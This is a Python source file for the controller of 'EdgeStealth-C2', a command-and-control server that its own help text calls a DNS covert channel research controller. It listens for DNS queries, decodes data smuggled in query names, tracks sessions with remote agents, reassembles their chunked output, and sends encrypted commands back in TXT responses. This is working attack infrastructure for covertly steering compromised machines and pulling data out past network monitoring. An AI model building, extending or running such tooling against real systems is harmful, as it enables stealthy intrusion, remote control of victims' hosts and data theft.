import socket, time, sys, threading, argparse, cvc_codec
from crypto import encrypt_symmetric
from message_fragmentation import (
    verify_and_unpack,
    verify_marker,
    TYPE_HEARTBEAT,
    TYPE_POLL,
)
from dns_response import dns_empty_response, dns_data_response, dns_empty_response
from reassembly import ReassemblyBuffer, check_missing_packets
from generate_key_pairs import generate_key_pairs
from log import log_error, log_info, log_success, log_warn
from prompt_toolkit.patch_stdout import patch_stdout
from prompt_toolkit.formatted_text import HTML
from Crypto.PublicKey import ECC
from dnslib import DNSRecord, QTYPE
from dataclasses import dataclass, field
import queue
from protocol import handle_assembled_message
from console import run_console, print_banner
from session import Session

@dataclass
class ControllerState:
    priv_key: object = None
    sessions: dict = field(default_factory=dict)
    sessions_lock: threading.Lock = field(default_factory=threading.Lock)
    active_session_id: object = None
    sock: socket.socket = field(
        default_factory=lambda: socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    )


def queue_response(session: Session, payload_bytes):
    session.pending_responses.put(payload_bytes)


def queue_encrypted(session: Session, plaintext_bytes):
    if not session.session_key:
        return
    enc = encrypt_symmetric(plaintext_bytes, session.session_key)
    if enc.get("success"):
        session.pending_responses.put(enc["message"])


def get_session(state: ControllerState, ip):
    with state.sessions_lock:
        return state.sessions.get(ip)

def get_or_create_session(state: ControllerState, addr):
    ip, port = addr
    created = False
    with state.sessions_lock:
        session = state.sessions.get(ip)
        if session is None:
            session = Session(session_id=ip)
            session.port = port
            state.sessions[ip] = session
            created = True
            if state.active_session_id is None:
                state.active_session_id = ip

    if created:
        log_success(f"New Session Established: {session.label()}")
    return session


def timeout_checker(state: ControllerState):
    while True:
        try:
            with state.sessions_lock:
                active_sessions = list(state.sessions.values())

            for session in active_sessions:
                # minimize overhead on network for inactive sessions
                if not session.state == "ACTIVE":
                    continue
                
                buf = session.buffer
                missing_requests = None

                with buf.lock:
                    if buf.last_received_time and session.session_key and buf.received_chunks:
                        if buf.resends_requests < 15:
                            for sid in list(buf.received_chunks.keys()):
                                session_buf = buf.received_chunks.get(sid)
                                if not session_buf:
                                    continue

                                total = session_buf["total"]
                                chunks = session_buf["chunks"]

                                if (total and chunks and len(chunks) < total and 
                                   (time.time() - buf.last_received_time) > 2.0):
                                    
                                    missing = check_missing_packets(chunks, total)
                                    if missing and session.pending_responses.empty():
                                        missing_requests = missing
                                        buf.resends_requests += 1
                                        buf.last_received_time = time.time()
                        else:
                            log_error(f"Connection timeout: Aborting chunk reassembly for session {session.id}.")
                            session.command_ready.set()

                if missing_requests:
                    log_warn(f"Session {session.id}: Requesting {len(missing_requests)} missing packet(s).")
                    resend_msg = f"RESEND:{','.join(str(i) for i in missing_requests)}"
                    
                    queue_encrypted(session, resend_msg.encode("utf-8"))

        except Exception as e:
            log_error(f"Timeout monitor error: {e}")

        time.sleep(2.0)


def listener(state: ControllerState):
    SERVER = ("0.0.0.0", 27381)
    retry_delay = 1

    while True:
        try:
            state.sock.bind(SERVER)
            log_success(f"DNS listener active on {SERVER[0]}:{SERVER[1]}")
            break
        except PermissionError:
            log_error(
                f"Permission denied while binding to port {SERVER[1]}. Elevated privileges may be required."
            )
            import sys

            sys.exit(1)
        except Exception as e:
            log_error(
                f"Unable to bind to {SERVER[0]}:{SERVER[1]}: {e}. Retrying in {retry_delay}s."
            )
            time.sleep(retry_delay)
            retry_delay = min(retry_delay * 2, 30)

    while True:
        try:
            data, addr = state.sock.recvfrom(65535)
            ip, port = addr
            if len(data) < 12:
                continue

            try:
                dns_request = DNSRecord.parse(data)
            except Exception as e:
                continue

            if dns_request.header.qr != 0:
                continue

            query_name = str(dns_request.q.qname).rstrip(".")
            raw_packet_bytes = cvc_codec.decode_domain_to_bytes(query_name)

            if not raw_packet_bytes:
                state.sock.sendto(dns_empty_response(dns_request), addr)
                continue

            marker = verify_marker(raw_packet_bytes)

            session = get_session(state, ip)
            if session is not None and session.port != port:
                    session.port = port
                    if session.session_key is not None:
                        log_info(f"Session {session.ip}: Transport port updated to {port}.")
                
            if marker == TYPE_HEARTBEAT:
                state.sock.sendto(dns_empty_response(dns_request), addr)
                continue
            if marker == TYPE_POLL:
                qtype_str = QTYPE[dns_request.q.qtype]
                if session and not session.pending_responses.empty() and qtype_str == "TXT":
                    addr = (session.ip, session.port)
                    try:
                        payload = session.pending_responses.get_nowait()
                        state.sock.sendto(dns_data_response(dns_request, payload), addr)
                    except queue.Empty:
                        state.sock.sendto(dns_empty_response(dns_request), addr)
                else:
                    state.sock.sendto(dns_empty_response(dns_request), addr)
                continue

            result = verify_and_unpack(raw_packet_bytes)
            if result is None:
                state.sock.sendto(dns_empty_response(dns_request), addr)
                continue
            

            session_id, index, total, chunk_data = result

            if total > 250000 or index >= total:
                state.sock.sendto(dns_empty_response(dns_request), addr)
                continue

            session = get_or_create_session(state, addr)
            session.touch()
            state.sock.sendto(dns_empty_response(dns_request), addr)

            is_complete = session.buffer.add_chunk(session_id, index, total, chunk_data)
            if not is_complete:
                continue

            full_msg_bytes = session.buffer.pop_complete(session_id)
            if not full_msg_bytes:
                continue

            result = handle_assembled_message(
                full_msg_bytes, state, session, queue_response, queue_encrypted
            )
            
            if isinstance(result, dict) and result.get("status") == "success":
                session.output_queue.put(result["output"])

        except Exception as e:
            log_error(f"DNS listener error: {e}")


def main(args):
    with patch_stdout():
        state = ControllerState()

        print_banner()

        if args.generate_keys:
            generate_key_pairs()
            return

        try:
            with open("private_key.pem", "r") as f:
                state.priv_key = ECC.import_key(f.read())
        except Exception:
            log_error("Missing private_key.pem. Run with --generate-keys before starting the controller.")
            return

        threads = [
            threading.Thread(target=listener, args=(state,), daemon=True),
            threading.Thread(target=timeout_checker, args=(state,), daemon=True),
        ]
        for t in threads:
            t.start()

        log_info("Awaiting agent registration.")

        run_console(state, queue_encrypted)


def parse_command_line():
    parser = argparse.ArgumentParser(description="EdgeStealth-C2 - DNS covert channel research controller")
    parser.add_argument(
        "--generate-keys",
        action="store_true",
        default=False,
        help="Generate controller signing keys",
    )
    return parser.parse_args()


if __name__ == "__main__":
    try:
        parsed_args = parse_command_line()
        main(parsed_args)
    except KeyboardInterrupt:
        sys.exit(0)
